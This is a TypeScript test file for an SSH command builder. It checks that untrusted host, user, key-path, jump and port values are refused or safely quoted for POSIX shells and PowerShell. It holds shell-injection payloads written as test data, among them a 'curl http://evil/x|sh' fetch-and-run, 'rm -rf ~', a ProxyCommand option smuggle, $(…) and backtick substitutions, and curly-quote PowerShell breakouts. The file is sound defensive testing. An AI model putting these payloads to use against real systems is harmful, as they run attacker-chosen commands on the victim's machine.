import assert from 'node:assert/strict';
import { test } from 'node:test';
import { buildSshCommand, endsInBackslashAfterSpace, isSafeSshHost, isSafeSshUser } from '../sshCommand';
import { EntityMetadata } from '../types';
import { pathWith } from './sshPath';

const entity = (over: Partial<EntityMetadata> = {}): EntityMetadata => ({
  id: 'e1',
  name: 'prod',
  host: 'example.com',
  user: 'deploy',
  isSshEnabled: true,
  ...over,
});

/**
 * `host` and `user` are NOT trusted input. An entity arrives from a shared NAS
 * folder (sync merge) or from a colleague's share, and the envelope's GCM tag
 * authenticates the container, not the plausibility of a field inside it. The
 * composed line is then handed to `terminal.sendText(command, true)` — the
 * `true` presses Enter — so an unquoted metacharacter is a local shell running
 * whatever the sender chose, on the click of Connect.
 *
 * `sshKeyPath` was quoted here from the start; `user@host` never was.
 */

test('a host carrying shell metacharacters is refused, not composed', () => {
  assert.equal(buildSshCommand(entity({ host: 'example.com; curl http://evil/x|sh' })), undefined);
  assert.equal(buildSshCommand(entity({ host: 'example.com`id`' })), undefined);
  assert.equal(buildSshCommand(entity({ host: 'example.com$(id)' })), undefined);
  assert.equal(buildSshCommand(entity({ host: 'a.com\nrm -rf ~' })), undefined);
});

test('a user carrying shell metacharacters is refused', () => {
  assert.equal(buildSshCommand(entity({ user: 'root; id' })), undefined);
  assert.equal(buildSshCommand(entity({ user: 'a b' })), undefined);
});

test('a host that would read as an ssh OPTION is refused', () => {
  // Not a shell problem: ssh's own parser takes a leading dash as a flag.
  assert.equal(buildSshCommand(entity({ host: '-oProxyCommand=sh -c id' })), undefined);
  assert.equal(isSafeSshHost('-oProxyCommand=x'), false);
  assert.equal(isSafeSshUser('-l'), false);
});

// ---- the connection-manager options (audit D7/B10) ---------------------------

test('with no pin the human line leaves ssh its own default, which ASKS', () => {
  // The distinction B10 turns on: a person in a terminal can be asked, so nothing is forced
  // and ssh prompts. Forcing accept-new here would remove the very question the audit wanted
  // put back. (The agent's exec, which has nobody to ask, keeps accept-new — see
  // sshExecCommand.ts.)
  assert.equal(buildSshCommand(entity()), 'ssh deploy@example.com');
});

test('with a pin the line demands a match against exactly that key', () => {
  const line = buildSshCommand(entity(), 'linux', { knownHostsFile: '/tmp/k/known_hosts' });

  assert.match(line ?? '', /StrictHostKeyChecking=yes/);
  assert.match(line ?? '', /UserKnownHostsFile="\/tmp\/k\/known_hosts"/);
  assert.equal((line ?? '').includes('accept-new'), false);
});

// --- the `remote` option (E1.S2 of PLAN_terminal_command_over_ssh, spec §S2.2 and §S2.5) ----------------------------
//
// ONE remote command as ONE argument: `-t` after the program word, `--` before the destination, the word last and
// quoted for the LOCAL parse only. Without the field nothing moves.

// C1 compares the builder with literal strings, NOT with itself. Every string below was PRINTED by the builder as it stood
// at commit db450e5 (the last one before the `remote` option existed: `git show db450e5:src_vs_code/src/sshCommand.ts`,
// compiled and run once, outside the repository), then pasted. Rows are fixtures, columns are option shapes, per platform.
// A row that differs from db450e5 is named in the comment above it, with the reason.



test('C4 the_remote_word_is_quoted_for_the_family_of_platform', () => {
  const command = "it's $(x) `y` \\";
  const remote = { command, tty: true };
  assert.equal(buildSshCommand(entity(), 'linux', { program: 'ssh', remote }), `ssh -t -- deploy@example.com 'it'"'"'s $(x) \`y\` \\'`);
  assert.equal(buildSshCommand(entity(), 'darwin', { program: 'ssh', remote }), `ssh -t -- deploy@example.com 'it'"'"'s $(x) \`y\` \\'`);
  // PowerShell 5.1 does not double the trailing backslash of a word with a space: refused on win32 (finding 6), not typed wrong.
  assert.equal(buildSshCommand(entity(), 'win32', { program: 'ssh', remote }), undefined);
  assert.equal(buildSshCommand(entity(), 'win32', { program: 'ssh', remote: { command: "it's $(x) `y`", tty: true } }), "ssh -t -- deploy@example.com 'it''s $(x) `y`'");
});

test('C4b a_curly_quote_in_the_remote_word_cannot_close_the_powershell_literal', () => {
  // Microsoft about_Quoting_Rules: U+2018, U+2019, U+201A and U+201B are single quotes in PowerShell 5.1 and 7.
  const remote = { command: 'x\u2019; calc; \u2019 it\u2019s \u2018x\u2019 \u201Ay\u201B', tty: true };
  assert.equal(
    buildSshCommand(entity(), 'win32', { program: 'ssh', remote }),
    `ssh -t -- deploy@example.com 'x\u2019\u2019; calc; \u2019\u2019 it\u2019\u2019s \u2018\u2018x\u2019\u2019 \u201A\u201Ay\u201B\u201B'`,
  );
});

// ---- the vault-data road into the line the pinned PowerShell parses (E1.S2 review, F1-sweep) ------------------------
//
// `sshKeyPath`, `user` and the jump value are entry data: sync, share and import write them, and nothing validates a key
// path beyond "is a string". On win32 the line is typed into PowerShell, where a DOUBLE-quoted word expands `$(…)`, `$name`
// and the backtick, and ends at U+201C, U+201D and U+201E as well as at the ASCII `"`. Every case below is a value that
// used to run LOCALLY on the click of Connect. The ordinary path keeps its `"…"` spelling (cmd reads it too).

const WIN = { builtInExists: () => false, pathProbe: pathWith() } as const;

test('S2 win32 a_key_path_that_a_double_quoted_powershell_word_would_run_is_a_single_quoted_word', () => {
  const cases: readonly (readonly [string, string])[] = [
    ['C:\\k\\$(calc)\\id', "'C:\\k\\$(calc)\\id'"],
    ['C:\\k\\$env:USERNAME', "'C:\\k\\$env:USERNAME'"],
    ['C:\\k\\`id`', "'C:\\k\\`id`'"],
    ['C:\\k\\a\u201C; calc; \u201D', "'C:\\k\\a\u201C; calc; \u201D'"],
    ['C:\\k\\a\u201E; calc; \u201E', "'C:\\k\\a\u201E; calc; \u201E'"],
    // Defence in depth: U+201F and U+2033 are not read as a double quote by 5.1 or 7 today, but they look like one.
    ['C:\\k\\a\u201F; calc; \u201F', "'C:\\k\\a\u201F; calc; \u201F'"],
    ['C:\\k\\a\u2033; calc; \u2033', "'C:\\k\\a\u2033; calc; \u2033'"],
    ["C:\\k\\a$(x)'b", "'C:\\k\\a$(x)''b'"],
    ['C:\\k\\a$(x)\u2019b', "'C:\\k\\a$(x)\u2019\u2019b'"],
  ];
  for (const [path, word] of cases) {
    assert.equal(buildSshCommand(entity({ sshKeyPath: path }), 'win32', WIN), `ssh -i ${word} deploy@example.com`, JSON.stringify(path));
  }
});

test('S4 win32 a_dollar_in_a_login_is_not_a_powershell_variable_in_the_destination_or_the_jump_value', () => {
  // `isSafeSshUser` admits `$` (a machine account is `HOST$`), and a bare `a$HOME@host` is expanded by PowerShell.
  assert.equal(buildSshCommand(entity({ user: 'a$HOME' }), 'win32', WIN), "ssh 'a$HOME@example.com'");
  assert.equal(buildSshCommand(entity({ user: 'CORP\\WS01$' }), 'win32', WIN), "ssh 'CORP\\WS01$@example.com'");
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, jump: 'a$HOME@bastion:2200' }), "ssh -J 'a$HOME@bastion:2200' deploy@example.com");
  assert.equal(buildSshCommand(entity({ user: 'a$HOME' }), 'win32', { ...WIN, remote: { command: 'id', tty: true } }), "ssh -t -- 'a$HOME@example.com' 'id'");
  // The ordinary words stay bare, and a domain backslash is literal in PowerShell.
  assert.equal(buildSshCommand(entity({ user: 'CORP\\alice' }), 'win32', { ...WIN, jump: 'j@b:2200' }), 'ssh -J j@b:2200 CORP\\alice@example.com');
});

test('S5 win32 a_word_PowerShell_argument_mode_would_read_as_something_else_is_quoted_and_a_plain_one_stays_bare', () => {
  // Measured on Windows PowerShell 5.1 (2026-11-10): `,` makes an array; a leading `@` is a splat or an error; a word that
  // starts with `-` and holds `:` splits at the colon (`-p:1` is `-p` and `1`). `= + @ [ ] :` inside a word are literal.
  const jump = (value: string): string | undefined => buildSshCommand(entity(), 'win32', { ...WIN, jump: value });
  assert.equal(jump('a@b'), 'ssh -J a@b deploy@example.com');
  assert.equal(jump('a=b+c@[2001:db8::1]:22'), 'ssh -J a=b+c@[2001:db8::1]:22 deploy@example.com');
  assert.equal(jump('@x'), "ssh -J '@x' deploy@example.com");
  assert.equal(jump('-p:1'), "ssh -J '-p:1' deploy@example.com");
  assert.equal(jump('a,b'), "ssh -J 'a,b' deploy@example.com");
  // The port is a number by type and a string by data (sync and import write JSON): it is a word like any other.
  assert.equal(buildSshCommand(entity({ port: 2200 }), 'win32', WIN), 'ssh -p 2200 deploy@example.com');
  assert.equal(buildSshCommand(entity({ port: '2200;calc' as never }), 'win32', WIN), "ssh -p '2200;calc' deploy@example.com");
});

test('T1 posix every_character_a_POSIX_shell_reads_is_inside_single_quotes_and_an_apostrophe_is_closed_around', () => {
  const cases: readonly (readonly [string, string])[] = [
    ['/k/$(id)/id', `'/k/$(id)/id'`],
    ['/k/`id`/id', "'/k/`id`/id'"],
    ['/k/a"b/id', `'/k/a"b/id'`],
    ['/k/a\\b/id', `'/k/a\\b/id'`],
    ['/k/a!b/id', `'/k/a!b/id'`],
    ['/k/a*b/id', `'/k/a*b/id'`],
    ['/k/a;b/id', `'/k/a;b/id'`],
    ["/k/O'Brien/id", `'/k/O'"'"'Brien/id'`],
    ['/k/a^b/id', `'/k/a^b/id'`],
    ['', "''"],
  ];
  for (const [path, word] of cases) {
    assert.equal(buildSshCommand(entity({ sshKeyPath: path }), 'linux'), path === '' ? 'ssh deploy@example.com' : `ssh -i ${word} deploy@example.com`, JSON.stringify(path));
  }
});

test('T4 posix a_jump_value_with_a_dollar_is_one_single_quoted_word_and_a_plain_chain_stays_bare', () => {
  // Measured in bash: `printf '<%s>' -J j$IFS-Fssh.cfg$IFS-lq@hop` is FOUR words, `-F ssh.cfg` and `-l q@hop` among them.
  assert.equal(buildSshCommand(entity(), 'linux', { jump: 'j$IFS-Fssh.cfg$IFS-lq@hop.example.com' }), "ssh -J 'j$IFS-Fssh.cfg$IFS-lq@hop.example.com' deploy@example.com");
  assert.equal(buildSshCommand(entity(), 'linux', { jump: 'a@b:2200,c@d' }), 'ssh -J a@b:2200,c@d deploy@example.com');
  assert.equal(buildSshCommand(entity(), 'linux', { jump: 'j@b;id' }), "ssh -J 'j@b;id' deploy@example.com");
});

test('T4 posix the_destination_is_quoted_by_the_same_rule', () => {
  assert.equal(buildSshCommand(entity({ user: 'j$IFS-Fssh.cfg$IFS-lq' }), 'linux'), "ssh 'j$IFS-Fssh.cfg$IFS-lq@example.com'");
  assert.equal(buildSshCommand(entity({ user: 'CORP\\alice' }), 'linux'), "ssh 'CORP\\alice@example.com'");
  assert.equal(buildSshCommand(entity({ host: '[2001:db8::1]' }), 'linux'), "ssh 'deploy@[2001:db8::1]'");
});

// ---- security review 2026-12-06, finding 6: a word with a space that ends in a backslash on a PowerShell line ---------------

test('T6 win32 a_word_with_a_space_that_ends_in_a_backslash_is_refused_and_the_same_word_without_one_is_not', () => {
  // Windows PowerShell 5.1 wraps `C:\my keys\` as `"C:\my keys\"` and does not double the backslash: ssh.exe reads `\"` as a literal quote.
  assert.equal(endsInBackslashAfterSpace('C:\\my keys\\'), true);
  assert.equal(endsInBackslashAfterSpace('C:\\mykeys\\'), false, 'no space: nothing to wrap');
  assert.equal(endsInBackslashAfterSpace('C:\\my keys\\id'), false);
  assert.equal(endsInBackslashAfterSpace('a b'), false);
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\my keys\\' }), 'win32', WIN), undefined);
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, knownHostsFile: 'C:\\my dir\\' }), undefined);
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, remote: { command: 'echo a b\\', tty: true } }), undefined);
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\mykeys\\' }), 'win32', WIN), 'ssh -i "C:\\mykeys\\" deploy@example.com');
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\my keys\\id' }), 'win32', WIN), 'ssh -i "C:\\my keys\\id" deploy@example.com');
  // A POSIX shell does not read a backslash in single quotes: nothing to refuse there.
  assert.equal(buildSshCommand(entity({ sshKeyPath: '/my keys/a\\' }), 'linux'), "ssh -i '/my keys/a\\' deploy@example.com");
});
